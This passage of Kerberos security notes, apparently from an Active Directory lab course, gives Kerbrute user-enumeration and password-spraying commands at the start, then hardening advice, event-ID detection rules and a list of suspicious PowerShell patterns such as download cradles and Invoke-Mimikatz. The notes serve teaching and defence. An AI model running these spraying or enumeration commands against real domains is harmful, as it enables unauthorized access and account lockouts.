| `bruteuser` | Brute-force a single user with a password list |
| Flag | Description |
| --- | --- |
| `--dc` | Target Domain Controller |
| `-d` / `--domain` | Target domain |
| `-o` / `--output` | Write results to file |
| `--safe` | Abort if any account gets locked out |
| `-t` / `--threads` | Number of threads (default: 10) |
| `-v` / `--verbose` | Show failures and errors |
| `--delay` | Delay between requests (milliseconds) |
### User Enumeration
Kerbrute sends AS-REQ messages without pre-authentication data. The KDC responds differently depending on whether the account exists: `PRINCIPAL UNKNOWN` for non-existent users, a pre-authentication prompt for valid ones. This enumeration does **not** increment the bad password counter and **cannot lock accounts**.
```bash
# Generic
./kerbrute userenum <USERLIST> --dc <DC_FQDN> -d <DOMAIN>

# Lab example
./kerbrute userenum users.txt --dc dc01.inlanefreight.local -d inlanefreight.local
```
### Password Spraying
Spraying via Kerberos is stealthier than LDAP or SMB spraying — failed pre-authentication generates Event 4768 + 4771, not 4625. But it **does increment the bad password counter** and **can lock accounts**. Use `--safe` to abort if a lockout is detected.
```bash
# Generic
./kerbrute passwordspray <USERLIST> <PASSWORD> --dc <DC_FQDN> -d <DOMAIN>

# Lab example
./kerbrute passwordspray users.txt inlanefreight2020 --dc dc01.inlanefreight.local -d inlanefreight.local

# With safety and delay
./kerbrute passwordspray users.txt Summer2024! --dc dc01.corp.local -d corp.local --safe --delay 1000
```
## Hardening & Mitigations
### AS-REPRoasting
- Don't disable pre-authentication. Ever. If a legacy app requires it, put that account on a short leash with a very long password.
- Set encryption to AES, not RC4.
- Monitor service account activity for anomalies.
```powershell
# Find all enabled accounts with pre-auth disabled
Get-ADUser -filter * -properties DoesNotRequirePreAuth | where {$_.DoesNotRequirePreAuth -eq "True" -and $_.Enabled -eq "True"}
```
### Kerberoasting
- Long, complex passwords on all service accounts. 25+ characters minimum.
- Use **Group Managed Service Accounts (GMSA)** — 240-byte passwords that rotate every 30 days automatically.
- Never put service accounts in Domain Admins. If a Kerberoastable account is DA, you went from any domain user to DA in two commands.
- Rotate the `krbtgt` password every 180 days.
```powershell
# Check when krbtgt password was last set
Get-ADUser krbtgt -Property PasswordLastSet
```
Microsoft provides [New-KrbtgtKeys.ps1](https://github.com/microsoft/New-KrbtgtKeys.ps1) for safe krbtgt password rotation with proper replication checks.
### Delegation Abuse
- Disable unconstrained delegation wherever possible. There is almost never a legitimate reason for it in modern environments.
- Put privileged accounts in the **Protected Users** security group — prevents their TGTs from being cached on delegation hosts.
- Flag sensitive accounts with **"Account is sensitive and cannot be delegated"** in AD.
- Follow least privilege — don't give random accounts GenericWrite over computer objects.
### Golden & Silver Tickets
- Least privilege access model across the domain.
- Separate non-interactive admin accounts from daily-use accounts.
- Don't expose RDP to the internet.
- MFA on OWA, VPNs, and any externally-facing auth.
- Deploy EDR/AV capable of detecting [Mimikatz](https://github.com/gentilkiwi/mimikatz) in memory.
- For Silver Tickets specifically: 25+ character passwords for service/machine accounts, use Managed Service Accounts with rotation.
### Pass-the-Ticket
- Monitor process creation and destruction events — unusual `cmd.exe` spawns with NetOnly logon type are suspicious.
- Watch for unusual TGT/TGS request patterns.
- Implement privileged identity management.
- Monitor named and anonymous pipes (tools: `Pipelist`, Pipe Monitor).
## Detection
### The Hard Part
Kerberos attacks don't exploit vulnerabilities — they abuse the protocol as designed. A Kerberoasting request looks identical to a legitimate TGS request. A Golden Ticket, once forged, produces normal-looking Kerberos traffic. Detection relies on finding anomalies in volume, timing, and metadata rather than obvious attack signatures.
Three challenges compound this: events come from multiple sources (client, target host, DC), legitimate Kerberos traffic is extremely high-volume, and most organizations don't baseline their Kerberos patterns.
### Key Event IDs
| Event ID | Source | Description |
| --- | --- | --- |
| `4624` | Target | Successful logon. Watch Logon Type 2 (interactive), 3 (network), 10 (RDP). Bulk 4624s in short windows are suspicious. |
| `4634` | Target | Successful logoff. |
| `4672` | Target | Special privileges assigned to new logon. Fires when admin-level tokens are created. Track which accounts get this — unexpected ones are red flags. |
| `4768` | DC | Kerberos TGT requested (AS-REQ). High volume from a single source = enumeration or spraying. |
| `4769` | DC | Kerberos service ticket requested (TGS-REQ). The main event for Kerberoasting detection. |
| `4770` | DC | Kerberos service ticket renewed. |
> Filter out `$` accounts (computer accounts, gMSAs, trust accounts) from your baselines — they generate huge volumes of legitimate Kerberos traffic that drowns out the signal.
### Detecting Golden/Silver Tickets
In Event 4624, look for these anomalies in the Account Domain field:
- The field is **blank**
- The field contains the **FQDN** (e.g., `inlanefreight.local`) instead of the short NETBIOS name (`INLANEFREIGHT`)
- The field contains `*.*.kiwi:` — a Mimikatz watermark from older versions
### Detecting Kerberoasting
Build a detection rule around Event 4769 with these filters:
| Field | Condition | Rationale |
| --- | --- | --- |
| Event ID | `4769` | Service ticket request |
| Service Name | `!= krbtgt` | Exclude normal TGT renewals |
| Service Name | Does not end with `$` | Exclude machine account tickets |
| Failure Code | `0x0` | Successful requests only |
| Encryption Type | `0x17` (RC4) | RC4 is weak and preferred by attackers |
| Ticket Options | `0x40810000` | Standard options used by Rubeus/Impacket |
### Encryption Strategy
Set AES as the preferred encryption type via Group Policy but **don't disable RC4** — it'll break things in most environments (older clients, cross-realm trusts, etc.). Instead, make RC4 requests rare by ensuring all accounts support AES. Then RC4 ticket requests become anomalous and easy to alert on.
Set up a **honeypot SPN account**: create a user account with an SPN, give it a very strong password, and monitor for any 4769 events against it. No legitimate service should ever request a ticket for this account. Any hit is guaranteed Kerberoasting.
### PowerShell Logging
Most Kerberos attack tools have PowerShell equivalents. Enable logging via GPO:
**Path:** Computer/User Configuration → Administrative Templates → Windows Components → Windows PowerShell → "Turn on Module Logging"
| Event ID | Log | Description |
| --- | --- | --- |
| `400` | PowerShell | Engine lifecycle (start/stop) |
| `800` | PowerShell | Pipeline execution details |
| `4100` | Operational | Script block error |
| `4103` | Operational | Module logging output |
| `4104` | Operational | Script block logging (full script text) |
Modules worth logging: `ActiveDirectory`, `CimCmdlets`, `GroupPolicy`, `Microsoft.WSMan.Management`, `NetAdapter`, `NetConnection`, `PSScheduledJob`, `ScheduledTasks`, `ServerManager`, `SmbShare`, `Microsoft.PowerShell.*`
### Suspicious PowerShell Activity
| Pattern | Why It's Suspicious |
| --- | --- |
| Remote PowerShell sessions | Should only come from admin accounts. Watch for unexpected source IPs. |
| `New-Object Net.WebClient.DownloadString` | .NET download cradles — loading scripts from remote URLs. |
| `Invoke-Expression` / `iex` | Executes strings as code. Almost always used for in-memory payloads. |
| `-enc` / `-E` / `Encoded` | Encoded commands — base64-encoded PowerShell to evade static detection. |
| `Invoke-Mimikatz` | PowerShell wrapper for Mimikatz. Always malicious. |
| `Invoke-TokenManipulation` | PowerSploit module for token impersonation. |
| `Invoke-CredentialInjection` | Injects cleartext credentials without generating Event 4648. |
| `FromBase64String` | Decoding base64 payloads — common obfuscation technique. |
| `-W` / `-WindowStyle Hidden` | Hidden window execution. Normal admin scripts don't hide themselves. |
| Execution policy changes (`bypass`) | Bypassing script execution restrictions. |
| `System.Reflection` | .NET reflection — used to load assemblies in memory (Mimikatz, Rubeus, etc.). |
### AMSI
The **Anti-Malware Scan Interface** (Windows 10/11) scans all script code before execution, including code injected into memory via reflection. It hooks into PowerShell, VBScript, JScript, and .NET. AMSI catches known malicious patterns that file-based AV would miss because the payload never touches disk. Requires a compatible AV engine — Microsoft Defender and AVG both support it.
